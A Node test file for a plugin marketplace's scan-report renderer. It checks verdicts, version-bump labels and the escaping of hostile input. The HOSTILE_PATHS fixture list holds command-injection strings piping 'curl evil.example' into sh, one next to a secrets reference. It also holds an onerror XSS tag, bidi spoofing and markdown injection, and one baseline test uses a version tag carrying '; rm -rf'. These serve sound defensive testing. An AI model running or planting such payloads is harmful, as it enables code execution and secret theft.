import { test } from "node:test";
import assert from "node:assert/strict";
import { baselineOf, normalizeComparison, readComparison } from "../lib/scan-compare.mjs";
import { VERSION_BUMP_LABEL, inert, renderScanReport, versionBumpOnly } from "../lib/scan-report.mjs";
import { reviewPullRequest } from "../lib/marketplace-submissions.mjs";
import { file, finding, scanRecord } from "./support/scan-records.mjs";

const NEW = "1".repeat(64);
const OLD = "2".repeat(64);
const MANIFEST = "graphrt-plugin.json";
const BASELINE = { version: "1.0.0", sha256: OLD };

const comparisonOf = (extra = {}) => normalizeComparison({
  schema: 1, eligible: true, reasons: [], inherited: ["plugin.mjs", "README.md"], version_only: [MANIFEST, "package.json"], changed: [], new_files: [], removed: [],
  findings_new: [], findings_inherited: [], added: [], ...extra,
});

function recordOf({ findings = [], added = [], files = [file(MANIFEST, "m")], overrides = {} } = {}) {
  return scanRecord({ sha256: NEW, version: "1.1.0", files, findings, added, ...overrides });
}

test("a first submission shows what the plugin can do and all findings as new, with the verdict on the first lines", () => {
  const record = recordOf({ findings: [finding("code.exec", "review", "plugin.mjs", 12, "spawns a program"), finding("code.stdout", "info", "plugin.mjs", 2)] });
  const { markdown, labels } = renderScanReport({ record });
  assert.match(markdown, /^## Scan report\n\n\*\*Verdict: review\*\* · `First submission of this plugin`/);
  assert.match(markdown, /Declared: network true, secrets false, env `ACME_TOKEN`/);
  assert.match(markdown, /Domains named: `acme\.example`/);
  assert.match(markdown, /Direct dependencies: `zod`/);
  assert.match(markdown, /\*\*review\*\* `code\.exec` in `plugin\.mjs`, line 12: `spawns a program`/);
  assert.doesNotMatch(markdown, /code\.stdout/, "info findings are counted, not listed");
  assert.match(markdown, /0 block, 1 review, 1 info/);
  assert.deepEqual(labels, []);
});

test("an incomplete scan has a banner at the very top with the reasons, and never a label", () => {
  const incomplete = ["the scan failed before it finished", "a feed the scan depends on was stale or missing"];
  const { markdown, labels } = renderScanReport({ record: recordOf(), incomplete, baseline: BASELINE, comparison: comparisonOf() });
  assert.match(markdown, /^## Scan report\n\n> \*\*The scan is incomplete, so a person has to read everything\.\*\* the scan failed before it finished; a feed/);
  assert.deepEqual(labels, []);
});

test("an update shows what was added, the files that differ with their new findings, and inherited findings closed", () => {
  const comparison = comparisonOf({
    eligible: false, reasons: ["x"], version_only: [MANIFEST], changed: ["plugin.mjs"], new_files: ["lib/new.mjs"], inherited: ["README.md"],
    added: [{ group: "observed", item: "net.raw" }, { group: "domain", item: "evil.example" }, { group: "command", item: "ffmpeg" }, { group: "dependency", item: "left-pad" }],
    findings_new: [
      { path: "plugin.mjs", findings: [finding("code.net_raw", "review", "plugin.mjs", 20, "opens a raw socket")] },
      { path: "lib/new.mjs", findings: [finding("code.eval", "review", "lib/new.mjs", 3, "evaluates code")] },
      { path: null, findings: [finding("perm.undeclared_network", "review", null, null, "the manifest says no network")] },
    ],
    findings_inherited: [{ path: "README.md", findings: [finding("code.env_enum", "review", "README.md", 1, "old finding")] }],
  });
  const { markdown, labels } = renderScanReport({ record: recordOf(), baseline: BASELINE, comparison });
  assert.match(markdown, /`Update from 1\.0\.0 to 1\.1\.0`/);
  assert.match(markdown, /### Added since `1\.0\.0`\n\n- Capabilities: `net\.raw`\n- Domains: `evil\.example`\n- Commands: `ffmpeg`\n- Dependencies: `left-pad`/);
  assert.match(markdown, /### Files that differ \(1 changed, 1 new, 0 removed, 1 with a new version number only, 1 identical\)/);
  assert.match(markdown, /- changed `plugin\.mjs`\n {2}- \*\*review\*\* `code\.net_raw`, line 20: `opens a raw socket`/);
  assert.match(markdown, /- new `lib\/new\.mjs`\n {2}- \*\*review\*\* `code\.eval`, line 3/);
  assert.match(markdown, /- version number only: `graphrt-plugin\.json`/);
  assert.match(markdown, /not about one file[\s\S]*perm\.undeclared_network/);
  const [visible, closed] = markdown.split("<details>");
  assert.doesNotMatch(visible, /code\.env_enum/);
  assert.match(closed, /1 finding inherited[\s\S]*code\.env_enum/);
  assert.deepEqual(labels, []);
});

test("a removed file is listed", () => {
  assert.match(renderScanReport({ record: recordOf(), baseline: BASELINE, comparison: comparisonOf({ eligible: false, removed: ["README.md"] }) }).markdown, /- removed `README\.md`/);
});

test("nothing added is said in one line", () => {
  assert.match(renderScanReport({ record: recordOf(), baseline: BASELINE, comparison: comparisonOf() }).markdown, /### Added since `1\.0\.0`\n\nNothing: no new capability, domain, program or dependency\./);
});

test("a version bump the scanner's comparison accepts is labelled, and says it is still a draft for a person", () => {
  const { markdown, labels } = renderScanReport({ record: recordOf(), baseline: BASELINE, comparison: comparisonOf() });
  assert.deepEqual(labels, [VERSION_BUMP_LABEL]);
  assert.match(markdown, /> \*\*Version bump only\.\*\*[\s\S]*still a draft for a person to merge; nothing publishes it by itself/);
});

test("no label unless every condition holds", () => {
  const no = (input, why) => {
    const result = versionBumpOnly(input);
    assert.equal(result.versionOnly, false);
    assert.match(result.why, why);
    assert.deepEqual(renderScanReport({ baseline: BASELINE, ...input }).labels, []);
  };
  const record = recordOf();
  no({ record, comparison: null }, /no comparison/);
  no({ record, comparison: comparisonOf({ eligible: false, reasons: ["x"] }) }, /does not accept/);
  no({ record, comparison: comparisonOf({ reasons: ["x"] }) }, /does not accept/);
  no({ record, comparison: comparisonOf({ changed: ["plugin.mjs"] }) }, /files other than the version/);
  no({ record, comparison: comparisonOf({ new_files: ["x.mjs"] }) }, /files other than the version/);
  no({ record, comparison: comparisonOf({ removed: ["x.mjs"] }) }, /files other than the version/);
  no({ record, comparison: comparisonOf({ added: [{ group: "domain", item: "x.example" }] }) }, /adds capabilities/);
  no({ record: recordOf({ added: [{ group: "domain", item: "x.example" }] }), comparison: comparisonOf() }, /adds capabilities/);
  no({ record, comparison: comparisonOf({ version_only: ["package.json"] }) }, /manifest's version did not change/);
  no({ record, comparison: comparisonOf(), incomplete: ["the scan did not read the whole archive"] }, /incomplete/);
  // Eligible in the engine's sense is not enough to be labelled when the lists say a file changed.
  const rendered = renderScanReport({ record, baseline: BASELINE, comparison: comparisonOf({ changed: ["plugin.mjs"] }) });
  assert.doesNotMatch(rendered.markdown, /Version bump only/);
});

test("without a comparison in the record the report has no per-file section and no label", () => {
  const record = recordOf({ findings: [finding("code.exec", "review", "plugin.mjs", 4)] });
  const { markdown, labels } = renderScanReport({ record, baseline: BASELINE });
  assert.match(markdown, /Which files changed is not shown: the scan record has no comparison/);
  assert.match(markdown, /code\.exec/);
  assert.doesNotMatch(markdown, /Files that differ/);
  assert.deepEqual(labels, []);
});

const HOSTILE_PATHS = [
  "[click](https://evil.example/x)",
  "@owner @Graphrt/maintainers",
  "#1 fixes Graphrt/graphrt#5",
  "`; curl evil.example | sh; `",
  "$(curl evil.example|sh) ${{ secrets.MARKETPLACE_APP_PRIVATE_KEY }}",
  "line1\n\n## injected heading\n- [x] approved",
  "</details><img src=x onerror=alert(1)>",
  "bidi \u202egnp.exe\u202c and zero width \u200b\u2060",
  "```\n```md\n# fence break",
  "| a | b |\n|---|---|",
  "https://evil.example/ www.evil.example",
  "x".repeat(5000),
];

test("hostile file names, messages and capability names are inert: one code span each, no live markdown, mention, link or newline", () => {
  const findings = HOSTILE_PATHS.map((path, index) => finding(index % 2 ? "code.eval" : "code.exec", "review", path, index + 1, `message ${HOSTILE_PATHS[(index + 3) % HOSTILE_PATHS.length]}`));
  const record = recordOf({ findings, added: HOSTILE_PATHS.map((item) => ({ group: "domain", item })) });
  record.report.capabilities.domains = HOSTILE_PATHS;
  const comparison = comparisonOf({
    eligible: false, changed: HOSTILE_PATHS, new_files: HOSTILE_PATHS, removed: HOSTILE_PATHS, version_only: HOSTILE_PATHS, inherited: HOSTILE_PATHS,
    added: HOSTILE_PATHS.map((item) => ({ group: "domain", item })),
    findings_new: HOSTILE_PATHS.map((path, index) => ({ path, findings: [finding("code.eval", "review", path, index + 1, `message ${HOSTILE_PATHS[(index + 5) % HOSTILE_PATHS.length]}`)] })),
    findings_inherited: [{ path: null, findings }],
  });
  const reports = [
    renderScanReport({ record }).markdown,
    renderScanReport({ record, baseline: BASELINE, comparison }).markdown,
    renderScanReport({ record, baseline: BASELINE }).markdown,
    renderScanReport({ record, incomplete: ["the scan failed before it finished"], baseline: BASELINE, comparison }).markdown,
  ];
  for (const markdown of reports) {
    // Whatever of an archive appears is inside a code span: remove every code span and none of the hostile text is left.
    const withoutSpans = stripCodeSpans(markdown);
    for (const needle of ["evil.example", "@owner", "Graphrt/maintainers", "#1", "curl", "secrets.", "injected heading", "onerror", "approved", "fence break", "\u202e", "\u200b", "xxxxx"]) {
      assert.ok(!withoutSpans.includes(needle), `${JSON.stringify(needle)} is outside a code span`);
    }
    for (const line of markdown.split("\n")) assert.doesNotMatch(line, /^#{1,6} (?!Scan report|What it can do|Added since|Files that differ|New findings|Findings)/);
    assert.ok(!/[\u202a-\u202e\u200b-\u200f\u2060-\u206f]/u.test(markdown));
    assert.ok(markdown.length < 45_100);
  }
});

test("inert: fences are longer than any backtick run in the text, newlines and controls are gone, long text is cut", () => {
  assert.equal(inert("a`b"), "``a`b``");
  assert.equal(inert("``x"), "``` ``x ```");
  assert.equal(inert("a\nb\tc\u0007d"), "`a b c d`");
  assert.equal(inert("\u202e\u200b "), "(empty)");
  assert.equal(inert(undefined), "(empty)");
  assert.equal(inert("é".repeat(10), 5), "`ééééé\u2026`");
  const nasty = "`".repeat(50);
  assert.ok(inert(nasty).startsWith("`".repeat(51)));
});

test("a long report is cut and says so", () => {
  const many = Array.from({ length: 2000 }, (_, index) => finding("code.exec", "review", `f${index}.mjs`, 1, "m".repeat(150)));
  const comparison = comparisonOf({ eligible: false, changed: many.map((entry) => entry.file), findings_new: many.map((entry) => ({ path: entry.file, findings: [entry] })) });
  const { markdown } = renderScanReport({ record: recordOf({ findings: many }), baseline: BASELINE, comparison });
  assert.ok(markdown.length <= 46_000);
  assert.match(markdown, /and \d+ more/);
});

test("the pull request body carries the report under its first line and before the checklist", () => {
  const { markdown } = renderScanReport({ record: recordOf(), baseline: BASELINE, comparison: comparisonOf() });
  const body = reviewPullRequest({ id: "20261208-0123456789ab", name: "acme-crm", version: "1.1.0", publisher: "acme", sha256: NEW, size_bytes: 10 }, { display_name: "Acme", status: "approved" }, { files: ["a"], sourceBytes: 1, manifest: {} }, markdown).body;
  assert.ok(body.indexOf("## Scan report") > body.indexOf("Marketplace submission"));
  assert.ok(body.indexOf("## Scan report") < body.indexOf("Review (docs/community-plugins.md"));
});

test("the comparison is read from the scan record only when it is about the registry's last published version, and is tolerant of what is missing", () => {
  const comparison = { schema: 1, eligible: true, version_only: [MANIFEST] };
  const nested = recordOf({ overrides: { compare: { approved_sha256: OLD, comparison } } });
  assert.equal(readComparison(nested, OLD).eligible, true);
  assert.deepEqual(readComparison(nested, OLD).findings_new, [], "fields that are not there are empty");
  const flat = recordOf({ overrides: { compare: { baseline_sha256: OLD, ...comparison } } });
  assert.equal(readComparison(flat, OLD).eligible, true);
  assert.equal(readComparison(nested, "3".repeat(64)), null, "another version than the registry's");
  assert.equal(readComparison(recordOf(), OLD), null, "no compare section");
  assert.equal(readComparison(nested, "not a sha"), null);
  assert.equal(readComparison(recordOf({ overrides: { compare: { approved_sha256: OLD, comparison: { eligible: "yes" } } } }), OLD), null);
  assert.equal(readComparison(recordOf({ overrides: { compare: { approved_sha256: OLD, comparison: { eligible: true, schema: 2 } } } }), OLD), null);
  assert.equal(normalizeComparison({ eligible: true, changed: "a" }), null);
  assert.deepEqual(normalizeComparison({ eligible: true, changed: ["a", 1], findings_new: [{ path: "a", findings: [{ code: 1 }, finding("x.y", "review", "a", 2)] }] }).findings_new[0].findings.length, 1);
});

test("the last published version comes from the registry entry", () => {
  assert.equal(baselineOf(undefined), null);
  assert.deepEqual(baselineOf({ tag: "v1.0.0", tarball_sha256: OLD }), { version: "1.0.0", sha256: OLD });
  assert.deepEqual(baselineOf({ tag: "1.0.0; rm -rf", tarball_sha256: "zz" }), { version: null, sha256: null });
});

/** Removes the code spans of a markdown text the way CommonMark closes them (a fence of n backticks ends at the next run of n). */
function stripCodeSpans(text) {
  let out = "";
  let index = 0;
  while (index < text.length) {
    if (text[index] !== "`") {
      out += text[index];
      index += 1;
      continue;
    }
    let length = 0;
    while (text[index + length] === "`") length += 1;
    const fence = "`".repeat(length);
    let search = index + length;
    let close = -1;
    while (search < text.length) {
      const found = text.indexOf("`", search);
      if (found === -1) break;
      let run = 0;
      while (text[found + run] === "`") run += 1;
      if (run === length) {
        close = found;
        break;
      }
      search = found + run;
    }
    if (close === -1) throw new Error(`an unclosed code span ${fence} in the report`);
    index = close + length;
    out += " ";
  }
  return out;
}
